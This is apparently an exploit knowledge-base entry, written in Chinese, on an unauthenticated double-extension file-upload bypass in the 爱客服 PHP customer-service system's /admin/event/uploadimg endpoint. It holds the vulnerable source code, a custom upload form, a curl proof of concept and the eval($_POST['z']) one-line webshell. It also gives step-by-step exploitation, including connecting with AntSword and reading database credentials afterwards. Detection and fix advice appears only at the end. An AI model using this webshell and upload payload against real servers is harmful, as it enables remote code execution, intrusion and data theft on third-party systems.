---
id: web-php-upload-aikefu-uploadimg-explode-first-extension-double-extension-webshell
title: 爱客服 PHP 在线客服系统 Event.php uploadimg 黑名单只取 explode('.')[1]：上传 jian.jpg.php 双扩展名绕过并落盘为 .php webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: aikefu-uploadimg-explode-first-extension-double-extension-webshell
tags:
- web
- php
- file-upload
- double-extension
- blacklist-bypass
- webshell
- thinkphp
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V933
  verified_at: '2026-11-17T23:01:30+08:00'
  notes: 已完整重读 content.md 与全部 24 张图。关键图：17 Event.php uploadimg() 源码（$arr=explode('.',$name); $ext=$arr[1]; 黑名单 html/htm/jsp/php/js；$file->move(ROOT_PATH.'./public/upload/files/', time())）；19 传 jian.php 返回 {"code":-1,"msg":"不支持该文件格式！"}；20 传 jian.jpg.php 返回 {"success":1,"url":"\/upload\/files\/1615259286.php"}（与卡 PoC 完全一致）；21 文件管理器确认 /www/wwwroot/kefu/public/upload/files/1615259286.php 落盘可执行。卡内源码块、payload、路由 /admin/event/uploadimg、字段 editormd-image-file、3.6 源码包标注（图16 PHP客服系统3.6全开源无限制版）均与原文一致。dedup 仅自身 exact，WeiPHP/LKT/Apache 备选后缀/TP get_image 等候选为不同产品/不同校验缺陷，非同链，dedup_review 成立；dup-scan 无本篇 pair。未设 affected_versions：3.6 仅为原文所获源码包标注，原文未声明受影响区间，避免过度声称（正文已如实注明）；TP5 会话包含草稿按重复跳过成立。未验证点：PoC 未本机复跑。
url: /docs/web/generic/file-upload/web-php-upload-aikefu-uploadimg-explode-first-extension-double-extension-webshell/
draft: false
kb_aliases:
- 爱客服 uploadimg 任意文件上传
- Event.php uploadimg 双扩展名
- jian.jpg.php 上传绕过
- editormd-image-file 上传
- 爱客服客服系统 getshell
---

## 一句话结论

爱客服 PHP 在线客服系统（ThinkPHP 二次开发，原文源码包标注 3.6 全开源无限制版）的 `application/admin/controller/Event.php` 中 `uploadimg()` 用 `explode(".", $_FILES[...]["name"])` 后只取 `$arr[1]` 作为扩展名做黑名单（html/htm/jsp/php/js），因此上传文件名为 `jian.jpg.php` 时检查读到的是 `jpg`、可通过；ThinkPHP 的 `move()` 以时间戳命名时保留原文件最后的 `.php` 扩展，文件落到 `/public/upload/files/<时间戳>.php`，即可未授权上传 PHP webshell 并执行。

## 原理

- **入口**：控制器 `application/admin/controller/Event.php` 的 `uploadimg()` 处理字段名为 `editormd-image-file` 的上传；路由为 `/admin/event/uploadimg`，页面没有上传点，但接口本身可直接 POST multipart 调用（原文复现未要求登录会话）。
- **缺陷代码**（原文源码截图）：
  ```php
  $file = $this->request->file("editormd-image-file");
  $name = $_FILES["editormd-image-file"]["name"];   // 客户端原始文件名，完全可控
  $arr  = explode(".", $name);
  $ext  = $arr[1];                                   // 只取第一个点之后的段
  if ($ext == 'html' || $ext == 'htm' || $ext == 'jsp' || $ext == 'php' || $ext == 'js') {
      return json_encode(["code" => -1, "msg" => "不支持该文件格式！"]);
  }
  $info = $file->move(ROOT_PATH . "./public/upload/files/", time());
  ```
- **绕过原理**：`explode(".")` 对 `jian.jpg.php` 得到 `["jian","jpg","php"]`，`$arr[1]` 是 `jpg`，不在黑名单 → 检查通过；但落盘时使用的是文件名最后一段扩展名 `.php`，检查的"扩展名"与实际保存的"扩展名"不是同一个东西（检查第一段、执行最后一段），形成双扩展名绕过。直接传 `jian.php` 时 `$arr[1]="php"` 命中黑名单，返回"不支持该文件格式！"。
- **落盘与执行**：`$file->move($path, time())` 以当前时间戳为基名、沿用原始扩展名，文件保存为 `public/upload/files/1615259286.php`；该目录位于 Web 根下（`/www/wwwroot/kefu/public/upload/files/`），PHP 直接按脚本执行，访问/连接该 URL 即 webshell。
- **为什么成立**：黑名单只比对文件名第一个点后的字符串（客户端可控、可任意构造多段），没有用 `pathinfo`/最后扩展名或 MIME/内容检测；保存名又保留最后扩展名；上传目录可执行 PHP。三者叠加使"黑名单 + 双扩展名"必然穿透。

## 触发条件

- 目标为爱客服 PHP 在线客服系统（原文源码包标注 3.6 全开源无限制版，ThinkPHP 二次开发），`/admin/event/uploadimg` 路由可达。
- 上传接口未强制登录或鉴权可绕过；`public/upload/files/` 目录可写且 Web 服务器允许执行 PHP。
- 客户端可控 `$_FILES["editormd-image-file"]["name"]`（multipart 的 filename 字段）。
- 目标未对 multipart 文件名做最后扩展名/内容类型二次校验。

## 利用步骤

1. 指纹与源码获取：页面底部署名 "Powered by 爱客服PHP在线客服系统"，按此找到同版本源码（原文为"PHP客服系统3.6全开源无限制版"）。
2. 源码审计：在 `application/admin/controller/Event.php` 找到 `uploadimg()`，确认 `$ext = explode(".", $name)[1]` 的黑名单写法与 `$file->move(ROOT_PATH."./public/upload/files/", time())` 的落盘行为。
3. 自建上传页面（接口无前端表单）：
   ```html
   <form action="http://target/admin/event/uploadimg" method="post" enctype="multipart/form-data">
     <input type="file" name="editormd-image-file" id="editormd-image-file">
     <input type="submit" name="submit" value="submit">
   </form>
   ```
4. 先传 `jian.php` 验证被黑名单拦截（响应 `{"code":-1,"msg":"不支持该文件格式！"}`），再传内容为 `<?php eval($_POST['z']);?>` 的 `jian.jpg.php`。
5. 响应返回 `{"success":1,"msg":"success","url":"\/upload\/files\/<时间戳>.php"}`，访问该 URL 并用蚁剑等客户端连接（POST 参数按马内容传递），取得 Web 权限。
6. 后渗透：读取 `config/database.php` 等配置拿数据库口令、进后台收集业务数据（原文用于取证打包）。

## PoC

```bash
# 直接构造 multipart 上传，filename 使用双扩展名 jian.jpg.php
curl -s -X POST 'http://target/admin/event/uploadimg' \
  -F 'editormd-image-file=@shell.jpg.php;filename=jian.jpg.php;type=image/jpeg' \
  -F 'submit=submit'
# 响应示例：{"success":1,"msg":"success","url":"\/upload\/files\/1615259286.php"}
```

```php
// shell.jpg.php 的内容（原文一句话马）
<?php eval($_POST['z']);?>
```

```text
# 对照：传 jian.php 时 $arr[1]="php" 命中黑名单
{"code":-1,"msg":"不支持该文件格式！","data":""}
# 传 jian.jpg.php 时 $arr[1]="jpg" 通过，落盘 /public/upload/files/1615259286.php
```

## 变体与关联

- 同类双扩展名/黑名单绕过：[[web-generic-file-upload-dedecms-album-add-zip-double-extension]]、[[web-generic-file-upload-dedecms-select-images-post-double-extension]]（末扩展名保留 + 中间扩展名通过检查）、[[web-generic-file-upload-extension-blacklist-trailing-space]]（黑名单后置空格/点）、[[web-generic-file-upload-blacklist-double-write-bypass]]。
- 变体：把中间段换成任意不在黑名单的扩展（`.png`/`.gif`），最后一段换 `.php`/`.phtml`/`.php5`（视目标解析配置）；也可用分号/`::$DATA` 等文件名技巧配合。
- 关联：[[web-php-file-inclusion-upload-jpg-script-tag-lfi]]（图片马 + 包含执行）为"上传但不可直接执行"时的替代路径。
- 边界：接口强制管理员登录、保存时统一重命名为无扩展/白名单扩展、上传目录禁止 PHP 执行（`php_flag engine off`）、改为 `pathinfo` 取最后扩展名并白名单校验时链不成立。

## 检测与防御

- **修复**：用 `pathinfo($name, PATHINFO_EXTENSION)` 取最后扩展名做白名单（只允许 jpg/png/gif 等）并校验 MIME/文件头；保存时统一重命名为随机串+安全扩展，不使用客户端文件名。
- **加固**：上传目录移出 Web 根或配置禁止脚本执行；`/admin/event/uploadimg` 加登录鉴权与权限校验；限制上传大小与文件内容特征（PHP 标签）。
- **检测**：multipart 文件名包含两个以上点（如 `*.jpg.php`）；`/admin/event/uploadimg` 返回成功且 URL 指向 `.php`；`public/upload/files/` 出现新增 `.php` 文件；Web 访问该目录下 PHP 文件并带 POST 参数（蚁剑特征 User-Agent/参数名）。
